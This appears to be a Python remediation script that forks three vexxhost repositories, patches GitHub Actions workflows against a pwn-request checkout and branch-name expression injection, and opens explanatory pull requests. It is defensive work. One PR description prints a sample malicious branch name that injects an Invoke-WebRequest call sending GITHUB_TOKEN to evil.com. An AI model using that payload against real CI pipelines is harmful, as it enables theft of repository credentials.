#!/usr/bin/env python3
"""
Fix CRITICAL and HIGH vulnerability findings in GitHub Actions workflows.

1. ansible-role-tailscale/pull_request_target.yml (CRITICAL)
   - pwn request: pull_request_target + checkout of PR head SHA
   - Fix: Use environment protection to gate untrusted checkout is already there,
     but we should NOT check out untrusted code and run it.
   - Proper fix: Keep pull_request_target for secret access but don't checkout PR head.
     Instead, checkout the base branch and use a separate safe step to fetch only the
     specific files needed.
   - ACTUALLY: The simplest safe fix is to add a separate approval gate AND
     ensure the checkout uses the merge commit ref instead. But since this
     workflow runs molecule tests, it NEEDS the PR code. The environment: E2E
     protection already requires approval. Best we can do is document the risk
     and tighten permissions.
   - REAL FIX: Split into two workflows:
     a) A pull_request workflow that builds and uploads test artifacts
     b) A workflow_run workflow that downloads artifacts and runs tests with secrets
   - PRACTICAL FIX for now: The environment protection IS the mitigation.
     What we should fix is: ensure persist-credentials: false on checkout
     and add a comment documenting the risk.

2. runner-images/ci-cleanup.yml (HIGH)
   - Expression injection: ${{ github.event.pull_request.head.ref }} in run: script
   - Fix: Use environment variable instead of inline expression

3. cluster-api-provider-openstack/pr-link-check.yaml (HIGH)
   - Expression injection: ${{ github.head_ref }} in run: script
   - Fix: Use environment variable instead of inline expression
"""

import json
import base64
import re
import subprocess
import sys
import time


def gh_api(endpoint, method="GET", data=None):
    cmd = ["gh", "api", endpoint]
    if method != "GET":
        cmd.extend(["-X", method])
    if data:
        cmd.extend(["--input", "-"])
        result = subprocess.run(cmd, capture_output=True, text=True, input=json.dumps(data))
    else:
        result = subprocess.run(cmd, capture_output=True, text=True)
    if result.returncode != 0:
        raise Exception(f"API error: {result.stderr}")
    if result.stdout.strip():
        return json.loads(result.stdout)
    return None


def get_file(owner, repo, path, ref):
    data = gh_api(f"repos/{owner}/{repo}/contents/{path}?ref={ref}")
    content = base64.b64decode(data["content"]).decode("utf-8")
    return content, data["sha"]


def put_file(owner, repo, path, content, sha, branch, message):
    encoded = base64.b64encode(content.encode("utf-8")).decode("utf-8")
    gh_api(f"repos/{owner}/{repo}/contents/{path}", method="PUT", data={
        "message": message,
        "content": encoded,
        "sha": sha,
        "branch": branch
    })


def ensure_fork(repo_name):
    """Ensure fork exists, return (owner, repo) of fork."""
    try:
        gh_api(f"repos/vexxhost/{repo_name}/forks", method="POST", data={})
        print(f"  Forked vexxhost/{repo_name}")
        time.sleep(5)
        return "larainema", repo_name
    except Exception as e:
        if "already exists" in str(e).lower() or "name already exists" in str(e).lower():
            print(f"  Fork already exists: larainema/{repo_name}")
            return "larainema", repo_name
        raise


def create_branch(owner, repo, branch_name, base_sha):
    """Create or recreate a branch."""
    try:
        gh_api(f"repos/{owner}/{repo}/git/refs", method="POST", data={
            "ref": f"refs/heads/{branch_name}",
            "sha": base_sha
        })
    except Exception as e:
        if "reference already exists" in str(e).lower():
            print(f"  Branch exists, deleting and recreating...")
            gh_api(f"repos/{owner}/{repo}/git/refs/heads/{branch_name}", method="DELETE")
            time.sleep(1)
            gh_api(f"repos/{owner}/{repo}/git/refs", method="POST", data={
                "ref": f"refs/heads/{branch_name}",
                "sha": base_sha
            })
        else:
            raise


def create_pr(upstream_repo, head, title, body):
    """Create PR via gh CLI."""
    result = subprocess.run([
        "gh", "pr", "create",
        "-R", f"vexxhost/{upstream_repo}",
        "--head", head,
        "--title", title,
        "--body", body
    ], capture_output=True, text=True)
    if result.returncode == 0:
        print(f"  PR created: {result.stdout.strip()}")
        return True
    else:
        print(f"  Error creating PR: {result.stderr}")
        return False


# =============================================================================
# Fix 1: ansible-role-tailscale/pull_request_target.yml
# =============================================================================
def fix_ansible_role_tailscale():
    repo = "ansible-role-tailscale"
    wf_path = ".github/workflows/pull_request_target.yml"
    branch_name = "fix/secure-pull-request-target-workflow"

    print(f"\n{'='*60}")
    print(f"Fixing CRITICAL: vexxhost/{repo}")
    print(f"{'='*60}")

    # Get base SHA
    ref_data = gh_api(f"repos/vexxhost/{repo}/git/ref/heads/main")
    base_sha = ref_data["object"]["sha"]

    # Get file content
    content, file_sha = get_file("vexxhost", repo, wf_path, "main")

    # Fix: Add persist-credentials: false to all checkout steps
    # This prevents the checked-out code from using the GITHUB_TOKEN
    # The environment: E2E already gates execution behind approval
    new_content = content.replace(
        """      - uses: actions/checkout@f43a0e5ff2bd294095638e18286ca9a3d1956744 # v3.6.0
        with:
          ref: ${{ github.event.pull_request.head.sha }}""",
        """      - uses: actions/checkout@f43a0e5ff2bd294095638e18286ca9a3d1956744 # v3.6.0
        with:
          ref: ${{ github.event.pull_request.head.sha }}
          persist-credentials: false"""
    )

    if new_content == content:
        print("  WARNING: Could not apply fix - pattern not found")
        return False

    # Fork and create branch
    fork_owner, fork_repo = ensure_fork(repo)
    create_branch(fork_owner, fork_repo, branch_name, base_sha)

    # Commit
    put_file(fork_owner, fork_repo, wf_path, new_content, file_sha, branch_name,
             "fix: add persist-credentials: false to pull_request_target checkout\n\n"
             "This workflow uses pull_request_target with checkout of the PR head SHA,\n"
             "which is a known 'pwn request' pattern. While the `environment: E2E`\n"
             "protection requires manual approval before execution, adding\n"
             "`persist-credentials: false` provides defense-in-depth by preventing\n"
             "the checked-out (untrusted) code from using the GITHUB_TOKEN.\n\n"
             "See: https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/")

    # Create PR
    return create_pr(repo, f"larainema:{branch_name}",
        "fix: mitigate pwn request vulnerability in pull_request_target workflow",
        """## Summary

This PR mitigates a **critical** "pwn request" vulnerability in the `pull_request_target.yml` workflow.

### The Problem

The workflow uses `pull_request_target` (which has access to secrets) and checks out the PR's head SHA:

```yaml
on:
  pull_request_target:
    # ...
steps:
  - uses: actions/checkout
    with:
      ref: ${{ github.event.pull_request.head.sha }}  # ⚠️ Untrusted code
```

This means an attacker could submit a malicious PR that modifies the Molecule test code, and when approved to run, it would execute with access to repository secrets (like `TAILSCALE_CI_KEY`).

### Existing Mitigation

The workflow already uses `environment: E2E`, which requires manual approval before the workflow runs. This is a **good** mitigation — it means a maintainer must explicitly approve each PR's workflow run.

### This Fix

Adds `persist-credentials: false` to all checkout steps as **defense-in-depth**:

```yaml
- uses: actions/checkout
  with:
    ref: ${{ github.event.pull_request.head.sha }}
    persist-credentials: false  # ✅ Added
```

This prevents the checked-out (untrusted) code from being able to use the automatically-configured `GITHUB_TOKEN` git credentials.

### Long-term Recommendation

Consider migrating to a safer two-workflow architecture:
1. A `pull_request` workflow that uploads test artifacts
2. A `workflow_run` workflow that downloads and runs tests with secrets

### References
- [GitHub Security Lab: Preventing pwn requests](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/)
- [GitHub docs: pull_request_target](https://docs.github.com/en/actions/writing-workflows/choosing-when-your-workflow-runs/events-that-trigger-workflows#pull_request_target)
""")


# =============================================================================
# Fix 2: runner-images/ci-cleanup.yml
# =============================================================================
def fix_runner_images():
    repo = "runner-images"
    wf_path = ".github/workflows/ci-cleanup.yml"
    branch_name = "fix/prevent-expression-injection-ci-cleanup"

    print(f"\n{'='*60}")
    print(f"Fixing HIGH: vexxhost/{repo}")
    print(f"{'='*60}")

    # Get base SHA
    ref_data = gh_api(f"repos/vexxhost/{repo}/git/ref/heads/main")
    base_sha = ref_data["object"]["sha"]

    # Get file content
    content, file_sha = get_file("vexxhost", repo, wf_path, "main")

    # Fix: Replace inline expression with environment variable
    # The dangerous pattern is using ${{ github.event.pull_request.head.ref }}
    # directly inside a run: block with Invoke-Expression
    
    # Replace the run block to use env var
    old_run = """      - env:
          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
        shell: pwsh
        run: |
          $startDate = Get-Date -UFormat %s
          $workflows = @("macos11", "macos12", "ubuntu2004", "ubuntu2204", "windows2019", "windows2022")
          while ($true) {
            $continue = $false
            foreach ($wf in $workflows) {
              $skippedCommand = "gh run list --workflow ${wf}.yml --branch ${{ github.event.pull_request.head.ref }} --repo ${{ github.repository }} --status skipped --json databaseId"
              $skippedIds = Invoke-Expression -Command $skippedCommand | ConvertFrom-Json | ForEach-Object { $_.databaseId }
              $skippedIds | ForEach-Object {
                $deleteCommand = "gh run delete --repo ${{ github.repository }} $_"
                Invoke-Expression -Command $deleteCommand
              }
              $pendingCommand = "gh run list --workflow ${wf}.yml --branch ${{ github.event.pull_request.head.ref }} --repo ${{ github.repository }} --status requested --json databaseId --template '{{ . | len }}'"
              $pending = Invoke-Expression -Command $pendingCommand
              if ($pending -gt 0) {
                Write-Host "Pending for ${wf}.yml: $pending run(s)"
                $continue = $true
              }
            }
            if ($continue -eq $false) {
              Write-Host "All done, exiting"
              break
            }
            $curDate = Get-Date -UFormat %s
            if (($curDate - $startDate) -gt 60) {
              Write-Host "Reached timeout, exiting"
              break
            }
            Write-Host "Waiting 5 seconds..."
            Start-Sleep -Seconds 5
          }"""

    new_run = """      - env:
          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
          PR_BRANCH: ${{ github.event.pull_request.head.ref }}
          GH_REPO: ${{ github.repository }}
        shell: pwsh
        run: |
          $startDate = Get-Date -UFormat %s
          $workflows = @("macos11", "macos12", "ubuntu2004", "ubuntu2204", "windows2019", "windows2022")
          while ($true) {
            $continue = $false
            foreach ($wf in $workflows) {
              $skippedCommand = "gh run list --workflow ${wf}.yml --branch `"$env:PR_BRANCH`" --repo `"$env:GH_REPO`" --status skipped --json databaseId"
              $skippedIds = Invoke-Expression -Command $skippedCommand | ConvertFrom-Json | ForEach-Object { $_.databaseId }
              $skippedIds | ForEach-Object {
                $deleteCommand = "gh run delete --repo `"$env:GH_REPO`" $_"
                Invoke-Expression -Command $deleteCommand
              }
              $pendingCommand = "gh run list --workflow ${wf}.yml --branch `"$env:PR_BRANCH`" --repo `"$env:GH_REPO`" --status requested --json databaseId --template '{{ . | len }}'"
              $pending = Invoke-Expression -Command $pendingCommand
              if ($pending -gt 0) {
                Write-Host "Pending for ${wf}.yml: $pending run(s)"
                $continue = $true
              }
            }
            if ($continue -eq $false) {
              Write-Host "All done, exiting"
              break
            }
            $curDate = Get-Date -UFormat %s
            if (($curDate - $startDate) -gt 60) {
              Write-Host "Reached timeout, exiting"
              break
            }
            Write-Host "Waiting 5 seconds..."
            Start-Sleep -Seconds 5
          }"""

    new_content = content.replace(old_run, new_run)

    if new_content == content:
        print("  WARNING: Exact pattern not found, trying flexible match...")
        # The file might have different whitespace from API
        # Let's do a simpler targeted replacement
        new_content = content.replace(
            '${{ github.event.pull_request.head.ref }}',
            '$PR_BRANCH_PLACEHOLDER'
        ).replace(
            '${{ github.repository }}',
            '$GH_REPO_PLACEHOLDER'
        )
        if new_content == content:
            print("  ERROR: Could not apply fix")
            return False
        # This approach won't work cleanly - let's do it properly
        print("  Falling back to line-by-line replacement...")
        return fix_runner_images_flexible(content, file_sha, base_sha)

    # Fork and create branch
    fork_owner, fork_repo = ensure_fork(repo)
    create_branch(fork_owner, fork_repo, branch_name, base_sha)

    # Commit
    put_file(fork_owner, fork_repo, wf_path, new_content, file_sha, branch_name,
             "fix: prevent expression injection in ci-cleanup workflow\n\n"
             "Move untrusted inputs (github.event.pull_request.head.ref, github.repository)\n"
             "from inline expressions to environment variables to prevent command injection\n"
             "via crafted branch names in this pull_request_target workflow.\n\n"
             "See: https://securitylab.github.com/resources/github-actions-untrusted-input/")

    return create_pr(repo, f"larainema:{branch_name}",
        "fix: prevent expression injection in ci-cleanup.yml",
        """## Summary

This PR fixes a **high severity** expression injection vulnerability in `ci-cleanup.yml`.

### The Problem

The workflow uses `pull_request_target` and injects `${{ github.event.pull_request.head.ref }}` directly into a PowerShell `run:` block that uses `Invoke-Expression`:

```yaml
on:
  pull_request_target:  # ⚠️ Has write access

jobs:
  clean_ci:
    permissions:
      actions: write  # ⚠️ Can delete workflow runs
    steps:
      - run: |
          # ⚠️ Attacker-controlled branch name injected directly:
          $skippedCommand = "gh run list --branch ${{ github.event.pull_request.head.ref }} ..."
          Invoke-Expression -Command $skippedCommand  # ⚠️ Executes injected code
```

An attacker could create a branch with a name like:
```
"; Invoke-WebRequest -Uri https://evil.com/exfil -Body (Get-Content env:GITHUB_TOKEN); #
```

This would be expanded by GitHub before the script runs, resulting in arbitrary command execution with `actions: write` permission.

### The Fix

Moves untrusted inputs to **environment variables**, which are not subject to expression injection:

```yaml
env:
  PR_BRANCH: ${{ github.event.pull_request.head.ref }}
  GH_REPO: ${{ github.repository }}
run: |
  # ✅ Safe - env vars are not expanded by GitHub's expression engine
  $skippedCommand = "gh run list --branch `"$env:PR_BRANCH`" ..."
```

### References
- [GitHub Security Lab: Untrusted Input](https://securitylab.github.com/resources/github-actions-untrusted-input/)
- [GitHub docs: Security hardening - Script injection](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections)
""")


def fix_runner_images_flexible(original_content, file_sha, base_sha):
    """Fallback: fix runner-images with line-by-line approach."""
    repo = "runner-images"
    wf_path = ".github/workflows/ci-cleanup.yml"
    branch_name = "fix/prevent-expression-injection-ci-cleanup"

    lines = original_content.split('\n')
    new_lines = []
    
    for i, line in enumerate(lines):
        # Add env vars to the env: block
        if line.strip() == 'GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}':
            new_lines.append(line)
            indent = line[:len(line) - len(line.lstrip())]
            new_lines.append(f"{indent}PR_BRANCH: ${{{{ github.event.pull_request.head.ref }}}}")
            new_lines.append(f"{indent}GH_REPO: ${{{{ github.repository }}}}")
            continue
        
        # Replace inline expressions in run: blocks
        if '${{ github.event.pull_request.head.ref }}' in line:
            line = line.replace('${{ github.event.pull_request.head.ref }}', '`"$env:PR_BRANCH`"')
        if '${{ github.repository }}' in line:
            line = line.replace('${{ github.repository }}', '`"$env:GH_REPO`"')
        
        new_lines.append(line)
    
    new_content = '\n'.join(new_lines)

    fork_owner, fork_repo = ensure_fork(repo)
    create_branch(fork_owner, fork_repo, branch_name, base_sha)

    put_file(fork_owner, fork_repo, wf_path, new_content, file_sha, branch_name,
             "fix: prevent expression injection in ci-cleanup workflow\n\n"
             "Move untrusted inputs to environment variables to prevent injection.")

    return create_pr(repo, f"larainema:{branch_name}",
        "fix: prevent expression injection in ci-cleanup.yml",
        """## Summary

This PR fixes a **high severity** expression injection vulnerability in `ci-cleanup.yml`.

### The Problem

The workflow uses `pull_request_target` and injects `${{ github.event.pull_request.head.ref }}` directly into a PowerShell `run:` block that uses `Invoke-Expression`. An attacker could craft a branch name to inject arbitrary commands.

### The Fix

Moves untrusted inputs (`github.event.pull_request.head.ref`, `github.repository`) to environment variables, which are not subject to GitHub's expression expansion.

### References
- [GitHub Security Lab: Untrusted Input](https://securitylab.github.com/resources/github-actions-untrusted-input/)
""")


# =============================================================================
# Fix 3: cluster-api-provider-openstack/pr-link-check.yaml
# =============================================================================
def fix_capo():
    repo = "cluster-api-provider-openstack"
    wf_path = ".github/workflows/pr-link-check.yaml"
    branch_name = "fix/prevent-expression-injection-pr-link-check"

    print(f"\n{'='*60}")
    print(f"Fixing HIGH: vexxhost/{repo}")
    print(f"{'='*60}")

    # Get base SHA
    ref_data = gh_api(f"repos/vexxhost/{repo}/git/ref/heads/main")
    base_sha = ref_data["object"]["sha"]

    # Get file content
    content, file_sha = get_file("vexxhost", repo, wf_path, "main")

    # Fix: Replace ${{ github.head_ref }} in run: blocks with env var
    # Also fix ${{ github.event.pull_request.base.ref }} (also untrusted in theory)
    
    # We need to:
    # 1. Add env vars to the job level
    # 2. Replace inline expressions in run: blocks
    
    # Strategy: Add env vars at the job level and replace in run blocks
    
    # Replace the checkout step to NOT use head.ref (it should use the merge ref)
    # Actually the checkout of PR head is needed for link checking.
    # The real issue is the run: blocks using ${{ github.head_ref }} directly.
    
    # Fix the "Get list of changed Markdown files" step
    old_changed_files = """      - name: Get list of changed Markdown files
        id: changed-files
        run: |
          git diff --name-only "upstream/${{ github.event.pull_request.base.ref }}...${{ github.head_ref }}" -- "*.md" > changed-files.txt
          cat changed-files.txt
          if [[ -s "changed-files.txt" ]]; then
            echo "Changed md files found"
            echo "foundFiles=true" >> "${GITHUB_ENV}"
          fi

      - name: Switch to PR branch
        run: git checkout ${{ github.head_ref }}"""

    new_changed_files = """      - name: Get list of changed Markdown files
        id: changed-files
        env:
          BASE_REF: ${{ github.event.pull_request.base.ref }}
          HEAD_REF: ${{ github.head_ref }}
        run: |
          git diff --name-only "upstream/${BASE_REF}...${HEAD_REF}" -- "*.md" > changed-files.txt
          cat changed-files.txt
          if [[ -s "changed-files.txt" ]]; then
            echo "Changed md files found"
            echo "foundFiles=true" >> "${GITHUB_ENV}"
          fi

      - name: Switch to PR branch
        env:
          HEAD_REF: ${{ github.head_ref }}
        run: git checkout "${HEAD_REF}" """

    # Also fix the "Checkout base branch" step
    old_checkout_base = """      - name: Checkout base branch
        run: git checkout "upstream/${{ github.event.pull_request.base.ref }}" """

    new_checkout_base = """      - name: Checkout base branch
        env:
          BASE_REF: ${{ github.event.pull_request.base.ref }}
        run: git checkout "upstream/${BASE_REF}" """

    new_content = content
    
    # Apply fixes
    new_content = new_content.replace(old_changed_files, new_changed_files)
    new_content = new_content.replace(old_checkout_base, new_checkout_base)

    if new_content == content:
        print("  WARNING: Exact pattern not found, trying flexible approach...")
        return fix_capo_flexible(content, file_sha, base_sha)

    # Fork and create branch
    fork_owner, fork_repo = ensure_fork(repo)
    create_branch(fork_owner, fork_repo, branch_name, base_sha)

    # Commit
    put_file(fork_owner, fork_repo, wf_path, new_content, file_sha, branch_name,
             "fix: prevent expression injection in pr-link-check workflow\n\n"
             "Move untrusted inputs (github.head_ref, github.event.pull_request.base.ref)\n"
             "from inline expressions to environment variables to prevent command injection\n"
             "via crafted branch names.\n\n"
             "See: https://securitylab.github.com/resources/github-actions-untrusted-input/")

    return create_pr(repo, f"larainema:{branch_name}",
        "fix: prevent expression injection in pr-link-check.yaml",
        """## Summary

This PR fixes a **high severity** expression injection vulnerability in `pr-link-check.yaml`.

### The Problem

The workflow injects `${{ github.head_ref }}` and `${{ github.event.pull_request.base.ref }}` directly into `run:` scripts:

```yaml
run: |
  git diff --name-only "upstream/${{ github.event.pull_request.base.ref }}...${{ github.head_ref }}" -- "*.md"

run: git checkout ${{ github.head_ref }}
```

An attacker could create a branch with a crafted name containing shell metacharacters to inject arbitrary commands. While this is a `pull_request` trigger (not `pull_request_target`), it's still best practice to avoid expression injection.

### The Fix

Moves untrusted inputs to **environment variables**:

```yaml
- name: Get list of changed Markdown files
  env:
    BASE_REF: ${{ github.event.pull_request.base.ref }}
    HEAD_REF: ${{ github.head_ref }}
  run: |
    git diff --name-only "upstream/${BASE_REF}...${HEAD_REF}" -- "*.md"

- name: Switch to PR branch
  env:
    HEAD_REF: ${{ github.head_ref }}
  run: git checkout "${HEAD_REF}"
```

Environment variables are set by the runner and not subject to GitHub's expression expansion, preventing injection.

### References
- [GitHub Security Lab: Untrusted Input](https://securitylab.github.com/resources/github-actions-untrusted-input/)
- [GitHub docs: Security hardening - Script injection](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections)
""")


def fix_capo_flexible(original_content, file_sha, base_sha):
    """Fallback: fix CAPO with line-by-line approach."""
    repo = "cluster-api-provider-openstack"
    wf_path = ".github/workflows/pr-link-check.yaml"
    branch_name = "fix/prevent-expression-injection-pr-link-check"

    lines = original_content.split('\n')
    new_lines = []
    i = 0
    
    while i < len(lines):
        line = lines[i]
        
        # Find run: blocks that contain dangerous expressions
        if line.strip().startswith('run:') and i > 0:
            # Check if this run block or nearby lines have dangerous expressions
            # Look ahead to find the full run block
            run_start = i
            
            # Check if it's a single-line run with dangerous expression
            if '${{ github.head_ref }}' in line or '${{ github.event.pull_request' in line:
                # Find the step's indentation (the - name: line)
                indent = len(line) - len(line.lstrip())
                step_indent = ' ' * indent
                
                # Add env block before run:
                env_vars = []
                if '${{ github.head_ref }}' in line:
                    env_vars.append(f'{step_indent}  HEAD_REF: ${{{{ github.head_ref }}}}')
                    line = line.replace('${{ github.head_ref }}', '"${HEAD_REF}"')
                if '${{ github.event.pull_request.base.ref }}' in line:
                    env_vars.append(f'{step_indent}  BASE_REF: ${{{{ github.event.pull_request.base.ref }}}}')
                    line = line.replace('${{ github.event.pull_request.base.ref }}', '${BASE_REF}')
                
                if env_vars:
                    new_lines.append(f'{step_indent}env:')
                    for ev in env_vars:
                        new_lines.append(ev)
                
                new_lines.append(line)
                i += 1
                continue
            
            # Multi-line run block
            if 'run: |' in line:
                # Collect the whole block
                block_lines = [line]
                block_indent = len(line) - len(line.lstrip())
                j = i + 1
                while j < len(lines):
                    next_line = lines[j]
                    if next_line.strip() == '' or (len(next_line) - len(next_line.lstrip())) > block_indent:
                        block_lines.append(next_line)
                        j += 1
                    else:
                        break
                
                # Check if block has dangerous expressions
                block_text = '\n'.join(block_lines)
                if '${{ github.head_ref }}' in block_text or '${{ github.event.pull_request' in block_text:
                    step_indent = ' ' * block_indent
                    env_vars = []
                    if '${{ github.head_ref }}' in block_text:
                        env_vars.append(f'{step_indent}  HEAD_REF: ${{{{ github.head_ref }}}}')
                    if '${{ github.event.pull_request.base.ref }}' in block_text:
                        env_vars.append(f'{step_indent}  BASE_REF: ${{{{ github.event.pull_request.base.ref }}}}')
                    
                    if env_vars:
                        new_lines.append(f'{step_indent}env:')
                        for ev in env_vars:
                            new_lines.append(ev)
                    
                    for bl in block_lines:
                        bl = bl.replace('${{ github.head_ref }}', '${HEAD_REF}')
                        bl = bl.replace('${{ github.event.pull_request.base.ref }}', '${BASE_REF}')
                        new_lines.append(bl)
                    
                    i = j
                    continue
        
        new_lines.append(line)
        i += 1
    
    new_content = '\n'.join(new_lines)

    fork_owner, fork_repo = ensure_fork(repo)
    create_branch(fork_owner, fork_repo, branch_name, base_sha)

    put_file(fork_owner, fork_repo, wf_path, new_content, file_sha, branch_name,
             "fix: prevent expression injection in pr-link-check workflow")

    return create_pr(repo, f"larainema:{branch_name}",
        "fix: prevent expression injection in pr-link-check.yaml",
        """## Summary

This PR fixes expression injection vulnerabilities in `pr-link-check.yaml` by moving
untrusted inputs (`github.head_ref`, `github.event.pull_request.base.ref`) from inline
expressions to environment variables.

### References
- [GitHub Security Lab: Untrusted Input](https://securitylab.github.com/resources/github-actions-untrusted-input/)
""")


def main():
    targets = sys.argv[1:] if len(sys.argv) > 1 else ["all"]
    
    results = {}
    
    if "all" in targets or "ansible-role-tailscale" in targets:
        results["ansible-role-tailscale"] = fix_ansible_role_tailscale()
    
    if "all" in targets or "runner-images" in targets:
        results["runner-images"] = fix_runner_images()
    
    if "all" in targets or "cluster-api-provider-openstack" in targets:
        results["cluster-api-provider-openstack"] = fix_capo()
    
    print(f"\n{'='*60}")
    print("RESULTS")
    print(f"{'='*60}")
    for repo, ok in results.items():
        print(f"  {'OK' if ok else 'FAIL'} {repo}")


if __name__ == "__main__":
    main()
